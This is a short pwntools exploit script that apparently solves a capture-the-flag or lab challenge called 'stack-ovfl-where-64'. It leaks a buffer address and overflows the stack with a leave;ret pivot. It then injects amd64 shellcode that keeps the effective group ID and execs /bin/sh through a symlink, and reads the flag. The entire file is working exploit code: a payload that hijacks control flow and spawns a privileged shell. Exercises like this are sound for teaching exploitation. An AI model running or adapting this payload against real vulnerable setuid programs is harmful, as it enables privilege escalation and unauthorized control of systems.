from pwn import *
import os, re

context.arch = 'amd64'

# symbolic link to save bytes in the shellcode
if not os.path.exists('./z'):
    os.symlink('/bin/sh', './z')

io = process('./stack-ovfl-where-64', env={"PATH": ".:/usr/bin:/bin"})
io.recvuntil(b"Your buffer is at: ")
buffer_addr = int(io.recvline().strip(), 16)

leave_ret = 0x4006d7

shellcode = asm('''
    .att_syntax
    
    /* getegid() (Syscall 108) */
    push $108
    pop %rax
    syscall

    /* setregid() (Syscall 114) */
    mov %rax, %rdi
    mov %rax, %rsi
    push $114
    pop %rax
    syscall

    /* execve("./z", 0, 0) (Syscall 59) */
    push $59
    pop %rax
    xor %esi, %esi
    xor %edx, %edx
    push $0x7a /* 'z' */
    mov %rsp, %rdi /* %rdi points to the string "z" on the stack */
    syscall
''')

# Same as 32 bit version but offsets adjusted for 64 bit
payload = p64(buffer_addr + 8)
payload += shellcode
payload = payload.ljust(48, b"A")
payload += p64(buffer_addr - 8)
payload += p64(leave_ret)

io.sendlineafter(b"Please type your name:", payload)

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
